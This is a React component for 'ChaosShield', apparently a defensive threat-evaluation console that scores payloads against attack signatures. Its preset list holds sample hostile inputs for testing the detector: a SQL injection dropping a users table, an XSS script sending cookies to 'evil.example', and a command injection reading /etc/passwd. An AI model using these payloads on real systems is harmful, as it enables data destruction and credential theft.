"use client";

import { useCallback, useEffect, useMemo, useState } from "react";
import {
  Activity,
  AlertTriangle,
  CheckCircle2,
  Code2,
  Database,
  Plus,
  RefreshCw,
  Search,
  ShieldAlert,
  ShieldCheck,
  ShieldX,
} from "lucide-react";
import {
  createClient,
  DEFAULT_API_BASE_URL,
  DefenseAction,
  EngineStatus,
  FilterTestResult,
  ThreatEvaluationResult,
  ThreatEventRecord,
  ThreatSignature,
} from "@/lib/api";

const PRESETS = [
  {
    label: "SQL Injection",
    tone: "rose",
    payload: "' OR 1=1; DROP TABLE users --",
  },
  {
    label: "DB Exfiltration",
    tone: "rose",
    payload: "curl exfiltrating sensitive customer database dump files via HTTP",
  },
  {
    label: "SSH Brute Force",
    tone: "amber",
    payload: "brute force password cracking attempt on admin SSH port failed login",
  },
  {
    label: "XSS Script",
    tone: "rose",
    payload: "<script>document.location='http://evil.example/?c='+document.cookie</script>",
  },
  {
    label: "Command Injection",
    tone: "rose",
    payload: "; cat /etc/passwd",
  },
  {
    label: "Benign Traffic",
    tone: "emerald",
    payload: "browse winter jackets catalog page two",
  },
];

function actionMeta(action: DefenseAction) {
  switch (action) {
    case "BLOCK_IMMEDIATELY":
      return {
        label: "BLOCK_IMMEDIATELY (403)",
        pill: "border-rose-500/40 bg-rose-500/15 text-rose-200",
        bar: "bg-rose-500",
        icon: ShieldX,
      };
    case "FLAG_FOR_AUDIT":
      return {
        label: "FLAG_FOR_AUDIT",
        pill: "border-amber-500/40 bg-amber-500/15 text-amber-200",
        bar: "bg-amber-400",
        icon: AlertTriangle,
      };
    default:
      return {
        label: "ALLOW_TRAFFIC (200)",
        pill: "border-emerald-500/40 bg-emerald-500/15 text-emerald-200",
        bar: "bg-emerald-400",
        icon: CheckCircle2,
      };
  }
}

export default function ChaosShieldConsole() {
  const apiUrl = DEFAULT_API_BASE_URL;
  const client = useMemo(() => createClient(apiUrl), [apiUrl]);
  const isRemote = !/^https?:\/\/(localhost|127\.0\.0\.1)(:\d+)?/i.test(apiUrl);

  const [online, setOnline] = useState<boolean | null>(null);
  const [wakeAttempt, setWakeAttempt] = useState(0);
  const [loading, setLoading] = useState(false);

  const [status, setStatus] = useState<EngineStatus | null>(null);
  const [signatures, setSignatures] = useState<ThreatSignature[]>([]);
  const [events, setEvents] = useState<ThreatEventRecord[]>([]);

  const [prompt, setPrompt] = useState(PRESETS[0].payload);
  const [evalBusy, setEvalBusy] = useState(false);
  const [evalResult, setEvalResult] = useState<ThreatEvaluationResult | null>(null);
  const [filterResult, setFilterResult] = useState<FilterTestResult | null>(null);
  const [evalError, setEvalError] = useState<string | null>(null);

  const [searchQuery, setSearchQuery] = useState("SQL injection attempt");
  const [searchResults, setSearchResults] = useState<string[]>([]);
  const [searchBusy, setSearchBusy] = useState(false);

  const [newSig, setNewSig] = useState("");
  const [sigBusy, setSigBusy] = useState(false);
  const [sigNotice, setSigNotice] = useState<string | null>(null);

  const isWaking = isRemote && online === false && wakeAttempt < 24;

  const loadAll = useCallback(async () => {
    setLoading(true);
    try {
      const [s, sigs, evs] = await Promise.all([
        client.getStatus(),
        client.getSignatures(),
        client.getEvents(),
      ]);
      setStatus(s);
      setSignatures(sigs);
      setEvents(evs);
      setOnline(s.status === "UP");
      setWakeAttempt(0);
    } catch {
      setOnline(false);
      setStatus(null);
      setWakeAttempt((p) => p + 1);
    } finally {
      setLoading(false);
    }
  }, [client]);

  useEffect(() => {
    void loadAll();
  }, [loadAll]);

  useEffect(() => {
    if (!isWaking) return;
    const t = window.setTimeout(() => void loadAll(), 5000);
    return () => window.clearTimeout(t);
  }, [isWaking, wakeAttempt, loadAll]);

  const handleEvaluate = async (overridePrompt?: string) => {
    const p = (overridePrompt ?? prompt).trim();
    if (!p) return;
    if (overridePrompt !== undefined) setPrompt(overridePrompt);
    setEvalBusy(true);
    setEvalError(null);
    setFilterResult(null);
    try {
      const res = await client.evaluate(p);
      setEvalResult(res);
      const evs = await client.getEvents();
      setEvents(evs);
    } catch (e) {
      setEvalError(e instanceof Error ? e.message : "Evaluation failed");
    } finally {
      setEvalBusy(false);
    }
  };

  const handleTestFilter = async () => {
    const p = prompt.trim();
    if (!p) return;
    setEvalBusy(true);
    setEvalError(null);
    try {
      const res = await client.testFilter(p);
      setFilterResult(res);
      const evs = await client.getEvents();
      setEvents(evs);
    } catch (e) {
      setEvalError(e instanceof Error ? e.message : "Filter test failed");
    } finally {
      setEvalBusy(false);
    }
  };

  const handleSearch = async () => {
    const q = searchQuery.trim();
    if (!q) return;
    setSearchBusy(true);
    try {
      const lines = await client.search(q);
      setSearchResults(lines);
    } catch {
      setSearchResults(["Search request failed — check backend status."]);
    } finally {
      setSearchBusy(false);
    }
  };

  const handleAddSignature = async (e: React.FormEvent) => {
    e.preventDefault();
    const text = newSig.trim();
    if (!text) return;
    setSigBusy(true);
    setSigNotice(null);
    try {
      const created = await client.addSignature(text);
      setNewSig("");
      setSigNotice(`Indexed '${created.id}' in ${created.storedIn}`);
      await loadAll();
    } catch (err) {
      setSigNotice(err instanceof Error ? `Failed: ${err.message}` : "Failed to index signature");
    } finally {
      setSigBusy(false);
    }
  };

  const blockPct = status ? Math.min(100, status.blockThreshold * 100) : 38;
  const auditPct = status ? Math.min(100, status.auditThreshold * 100) : 50;
  const scorePct = evalResult ? Math.min(100, Math.max(0, evalResult.lowestScore * 100)) : 0;

  return (
    <main className="mx-auto max-w-6xl px-5 py-8 space-y-6">
      {/* Header */}
      <header className="rounded-2xl border border-slate-800/80 bg-panel backdrop-blur-xl p-5 space-y-4">
        <div className="flex flex-wrap items-center justify-between gap-4">
          <div className="flex items-center gap-3.5">
            <div className="flex h-11 w-11 items-center justify-center rounded-xl border border-emerald-400/30 bg-emerald-500/15 text-emerald-300">
              <ShieldAlert className="h-5 w-5" />
            </div>
            <div>
              <h1 className="text-xl font-bold tracking-tight text-white">ChaosShield Engine</h1>
              <p className="text-xs text-slate-400">
                Real-Time Threat Evaluation &amp; 768D Vector Defense Console
              </p>
            </div>
          </div>

          <div className="flex flex-wrap items-center gap-2.5">
            <span
              className={`inline-flex items-center gap-2 rounded-full border px-3 py-1 text-xs font-medium ${
                online === true
                  ? "border-emerald-500/35 bg-emerald-500/10 text-emerald-300"
                  : online === null || isWaking
                  ? "border-amber-500/35 bg-amber-500/10 text-amber-200"
                  : "border-rose-500/35 bg-rose-500/10 text-rose-300"
              }`}
            >
              <span
                className={`h-2 w-2 rounded-full ${
                  online === true
                    ? "bg-emerald-400 shadow-[0_0_8px_rgba(52,211,153,0.8)]"
                    : online === null || isWaking
                    ? "animate-pulse bg-amber-400"
                    : "bg-rose-400"
                }`}
              />
              {online === true
                ? "Engine Online"
                : online === null
                ? "Connecting..."
                : isWaking
                ? "Waking Backend..."
                : "Engine Offline"}
            </span>

            <button
              type="button"
              onClick={() => void loadAll()}
              className="inline-flex items-center gap-1.5 rounded-xl border border-slate-700/80 bg-slate-900/70 px-3 py-1.5 text-xs font-medium text-slate-200 hover:border-cyan-400/40 transition"
            >
              <RefreshCw className={`h-3.5 w-3.5 ${loading ? "animate-spin" : ""}`} />
              Refresh
            </button>
          </div>
        </div>

        {/* Cloud-start notice */}
        {online === false && (
          <div
            className={`rounded-xl border px-4 py-3 text-xs ${
              isWaking
                ? "border-amber-500/30 bg-amber-950/30 text-amber-200"
                : "border-rose-500/30 bg-rose-950/30 text-rose-200"
            }`}
          >
            {isWaking ? (
              <>
                Connecting to ChaosShield cloud backend at{" "}
                <span className="font-mono">{apiUrl}</span> (Render free tier cold start takes
                ~30–90s). Auto-retrying (<span className="font-mono">{wakeAttempt}/24</span>)…
              </>
            ) : (
              <>
                Backend not reachable at <span className="font-mono">{apiUrl}</span>. Deploy{" "}
                <span className="font-mono text-white">render.yaml</span> from{" "}
                <span className="font-mono text-white">RudranshChandell/ChaosShield</span> on Render
                (or run Docker Compose locally) and click <strong>Refresh</strong>.
              </>
            )}
          </div>
        )}

        {/* Runtime Mode Telemetry Strip (transparently shows real active backends) */}
        <div className="grid grid-cols-2 sm:grid-cols-3 lg:grid-cols-6 gap-2.5 pt-1">
          {[
            { label: "Vector Backend", value: status?.vectorBackend ?? "—" },
            { label: "Embeddings", value: status?.embeddingMode ?? "—" },
            { label: "Remediation", value: status?.remediationMode ?? "—" },
            { label: "Kafka Consumers", value: status ? (status.kafkaEnabled ? "ENABLED" : "STANDBY") : "—" },
            { label: "Block / Audit", value: status ? `≤ ${status.blockThreshold} / ≤ ${status.auditThreshold}` : "—" },
            { label: "Signatures", value: status ? String(status.indexedSignatures) : "—" },
          ].map((item) => (
            <div
              key={item.label}
              className="rounded-xl border border-slate-800/80 bg-slate-950/50 px-3 py-2"
            >
              <div className="text-[10px] font-semibold uppercase tracking-wider text-slate-400">
                {item.label}
              </div>
              <div className="mt-0.5 truncate font-mono text-xs text-cyan-200" title={item.value}>
                {item.value}
              </div>
            </div>
          ))}
        </div>
      </header>

      {/* Main grid */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-5">
        {/* Threat Evaluator */}
        <section className="lg:col-span-7 rounded-2xl border border-slate-800/80 bg-panel p-5 space-y-4">
          <div className="flex items-center justify-between">
            <h2 className="flex items-center gap-2 text-sm font-semibold text-white">
              <ShieldCheck className="h-4 w-4 text-emerald-400" />
              Interactive Threat Evaluator &amp; WAF Filter
            </h2>
            <span className="font-mono text-[10px] text-slate-400">GET /api/threats/evaluate</span>
          </div>

          {/* Presets */}
          <div className="flex flex-wrap gap-1.5">
            {PRESETS.map((preset) => (
              <button
                key={preset.label}
                type="button"
                onClick={() => void handleEvaluate(preset.payload)}
                className={`rounded-lg border px-2.5 py-1 text-[11px] font-medium transition ${
                  preset.tone === "emerald"
                    ? "border-emerald-500/30 bg-emerald-500/10 text-emerald-200 hover:bg-emerald-500/20"
                    : preset.tone === "amber"
                    ? "border-amber-500/30 bg-amber-500/10 text-amber-200 hover:bg-amber-500/20"
                    : "border-rose-500/30 bg-rose-500/10 text-rose-200 hover:bg-rose-500/20"
                }`}
              >
                {preset.label}
              </button>
            ))}
          </div>

          <textarea
            value={prompt}
            onChange={(e) => setPrompt(e.target.value)}
            rows={3}
            placeholder="Paste an HTTP query, log message, or attack payload..."
            className="w-full rounded-xl border border-slate-700/80 bg-slate-950/70 p-3 font-mono text-xs text-slate-100 placeholder:text-slate-500 focus:border-cyan-400/50 focus:outline-none"
          />

          <div className="flex flex-wrap gap-2.5">
            <button
              type="button"
              disabled={evalBusy || online !== true}
              onClick={() => void handleEvaluate()}
              className="rounded-xl bg-gradient-to-r from-emerald-500 to-teal-400 px-4 py-2 text-xs font-semibold text-slate-950 hover:brightness-110 disabled:opacity-45 transition"
            >
              {evalBusy ? "Evaluating..." : "Evaluate Payload"}
            </button>
            <button
              type="button"
              disabled={evalBusy || online !== true}
              onClick={() => void handleTestFilter()}
              className="rounded-xl border border-cyan-500/35 bg-cyan-500/10 px-4 py-2 text-xs font-semibold text-cyan-200 hover:bg-cyan-500/20 disabled:opacity-45 transition"
            >
              Test Servlet 403 Filter (/api/inspect)
            </button>
          </div>

          {evalError && (
            <div className="rounded-xl border border-rose-500/30 bg-rose-950/30 px-3 py-2 text-xs text-rose-200">
              {evalError}
            </div>
          )}

          {filterResult && (
            <div
              className={`rounded-xl border px-4 py-3 text-xs font-mono ${
                filterResult.httpStatus === 403
                  ? "border-rose-500/35 bg-rose-950/30 text-rose-200"
                  : "border-emerald-500/35 bg-emerald-950/30 text-emerald-200"
              }`}
            >
              <div className="font-semibold mb-1">
                Servlet Filter HTTP {filterResult.httpStatus}
              </div>
              <pre className="whitespace-pre-wrap break-all text-[11px] opacity-90">
                {JSON.stringify(filterResult.body, null, 2)}
              </pre>
            </div>
          )}

          {evalResult && (() => {
            const meta = actionMeta(evalResult.action);
            const Icon = meta.icon;
            return (
              <div className="rounded-xl border border-slate-700/80 bg-slate-950/70 p-4 space-y-3">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <span className={`inline-flex items-center gap-1.5 rounded-full border px-3 py-1 text-xs font-semibold ${meta.pill}`}>
                    <Icon className="h-3.5 w-3.5" />
                    {meta.label}
                  </span>
                  <span className="font-mono text-xs text-slate-300">
                    Cosine Distance:{" "}
                    <strong className="text-white">{evalResult.lowestScore.toFixed(4)}</strong>
                  </span>
                </div>

                {/* Cosine Distance Gauge */}
                <div className="space-y-1">
                  <div className="relative h-2.5 w-full overflow-hidden rounded-full bg-slate-800">
                    <div
                      className={`h-full transition-all duration-300 ${meta.bar}`}
                      style={{ width: `${scorePct}%` }}
                    />
                    <div
                      className="absolute top-0 bottom-0 w-0.5 bg-rose-300/90"
                      style={{ left: `${blockPct}%` }}
                      title={`Block threshold: ${status?.blockThreshold ?? 0.38}`}
                    />
                    <div
                      className="absolute top-0 bottom-0 w-0.5 bg-amber-300/90"
                      style={{ left: `${auditPct}%` }}
                      title={`Audit threshold: ${status?.auditThreshold ?? 0.50}`}
                    />
                  </div>
                  <div className="flex justify-between font-mono text-[10px] text-slate-400">
                    <span>0.00 (exact threat)</span>
                    <span>Block ≤ {status?.blockThreshold ?? 0.38} · Audit ≤ {status?.auditThreshold ?? 0.5}</span>
                    <span>1.00 (benign)</span>
                  </div>
                </div>

                <div className="text-xs text-slate-300">
                  <span className="text-slate-400">Matched Signature: </span>
                  <span className="font-mono text-white">{evalResult.matchedAttackType}</span>
                </div>

                {evalResult.autoPatchCode && (
                  <div className="rounded-lg border border-slate-800 bg-black/50 p-3">
                    <div className="mb-1.5 flex items-center gap-1.5 text-[10px] font-semibold uppercase tracking-wider text-cyan-300">
                      <Code2 className="h-3.5 w-3.5" />
                      Suggested Remediation Snippet
                    </div>
                    <pre className="overflow-x-auto font-mono text-[11px] leading-relaxed text-emerald-200">
                      {evalResult.autoPatchCode}
                    </pre>
                  </div>
                )}
              </div>
            );
          })()}
        </section>

        {/* Right column: KNN Search + Ingest Signature */}
        <div className="lg:col-span-5 space-y-5">
          {/* KNN Search */}
          <section className="rounded-2xl border border-slate-800/80 bg-panel p-5 space-y-3">
            <h2 className="flex items-center gap-2 text-sm font-semibold text-white">
              <Search className="h-4 w-4 text-cyan-400" />
              KNN Vector Similarity Search (Top-3)
            </h2>
            <div className="flex gap-2">
              <input
                value={searchQuery}
                onChange={(e) => setSearchQuery(e.target.value)}
                placeholder="Query attack pattern..."
                className="flex-1 rounded-xl border border-slate-700/80 bg-slate-950/70 px-3 py-2 font-mono text-xs text-slate-100 focus:border-cyan-400/50 focus:outline-none"
              />
              <button
                type="button"
                disabled={searchBusy || online !== true}
                onClick={() => void handleSearch()}
                className="rounded-xl border border-cyan-500/35 bg-cyan-500/15 px-3.5 py-2 text-xs font-semibold text-cyan-200 hover:bg-cyan-500/25 disabled:opacity-45 transition"
              >
                {searchBusy ? "..." : "Search"}
              </button>
            </div>
            {searchResults.length > 0 && (
              <pre className="max-h-48 overflow-auto rounded-xl border border-slate-800 bg-slate-950/70 p-3 font-mono text-[11px] leading-relaxed text-slate-200">
                {searchResults.join("\n")}
              </pre>
            )}
          </section>

          {/* Ingest New Threat Signature */}
          <section className="rounded-2xl border border-slate-800/80 bg-panel p-5 space-y-3">
            <h2 className="flex items-center gap-2 text-sm font-semibold text-white">
              <Database className="h-4 w-4 text-amber-400" />
              Indexed Threat Signatures ({signatures.length})
            </h2>
            <form onSubmit={(e) => void handleAddSignature(e)} className="flex gap-2">
              <input
                value={newSig}
                onChange={(e) => setNewSig(e.target.value)}
                placeholder="Add new attack signature..."
                className="flex-1 rounded-xl border border-slate-700/80 bg-slate-950/70 px-3 py-2 text-xs text-slate-100 focus:border-amber-400/50 focus:outline-none"
              />
              <button
                type="submit"
                disabled={sigBusy || online !== true}
                className="inline-flex items-center gap-1 rounded-xl border border-amber-500/35 bg-amber-500/15 px-3 py-2 text-xs font-semibold text-amber-200 hover:bg-amber-500/25 disabled:opacity-45 transition"
              >
                <Plus className="h-3.5 w-3.5" />
                Index
              </button>
            </form>
            {sigNotice && (
              <div className="font-mono text-[11px] text-emerald-300">{sigNotice}</div>
            )}
            <div className="max-h-56 overflow-y-auto space-y-1.5 pr-1">
              {signatures.map((sig) => (
                <div
                  key={sig.id}
                  className="rounded-lg border border-slate-800/80 bg-slate-950/60 px-3 py-2 text-xs"
                >
                  <div className="flex items-center justify-between gap-2 font-mono text-[10px] text-slate-400">
                    <span>ID: {sig.id}</span>
                    <span className="rounded bg-slate-800 px-1.5 py-0.5 text-cyan-200">
                      {sig.dimensions}D · {sig.source}
                    </span>
                  </div>
                  <div className="mt-1 text-slate-200">{sig.attackType}</div>
                </div>
              ))}
              {signatures.length === 0 && (
                <p className="text-xs text-slate-500">Waiting for engine signatures…</p>
              )}
            </div>
          </section>
        </div>
      </div>

      {/* Live Evaluation Feed */}
      <section className="rounded-2xl border border-slate-800/80 bg-panel p-5 space-y-3">
        <div className="flex items-center justify-between">
          <h2 className="flex items-center gap-2 text-sm font-semibold text-white">
            <Activity className="h-4 w-4 text-emerald-400" />
            Live Evaluation Feed ({events.length})
          </h2>
          <span className="font-mono text-[10px] text-slate-400">GET /api/threats/events</span>
        </div>
        {events.length === 0 ? (
          <p className="text-xs text-slate-500">
            No evaluations recorded yet — click any preset above to run a live check.
          </p>
        ) : (
          <div className="overflow-x-auto">
            <table className="w-full text-left text-xs">
              <thead>
                <tr className="border-b border-slate-800 text-[10px] uppercase tracking-wider text-slate-400">
                  <th className="py-2 pr-3">Action</th>
                  <th className="py-2 pr-3">Score</th>
                  <th className="py-2 pr-3">Payload</th>
                  <th className="py-2 pr-3">Backend</th>
                  <th className="py-2">Time</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800/60">
                {events.map((ev, i) => {
                  const meta = actionMeta(ev.action);
                  return (
                    <tr key={`${ev.timestamp}-${i}`}>
                      <td className="py-2 pr-3 whitespace-nowrap">
                        <span className={`inline-block rounded-full border px-2 py-0.5 text-[10px] font-semibold ${meta.pill}`}>
                          {ev.action}
                        </span>
                      </td>
                      <td className="py-2 pr-3 font-mono text-white">{ev.score.toFixed(4)}</td>
                      <td className="py-2 pr-3 font-mono text-[11px] text-slate-300 max-w-xs truncate" title={ev.payload}>
                        {ev.payload}
                      </td>
                      <td className="py-2 pr-3 font-mono text-[10px] text-cyan-300 whitespace-nowrap">
                        {ev.vectorBackend}
                      </td>
                      <td className="py-2 font-mono text-[10px] text-slate-400 whitespace-nowrap">
                        {new Date(ev.timestamp).toLocaleTimeString()}
                      </td>
                    </tr>
                  );
                })}
              </tbody>
            </table>
          </div>
        )}
      </section>
    </main>
  );
}
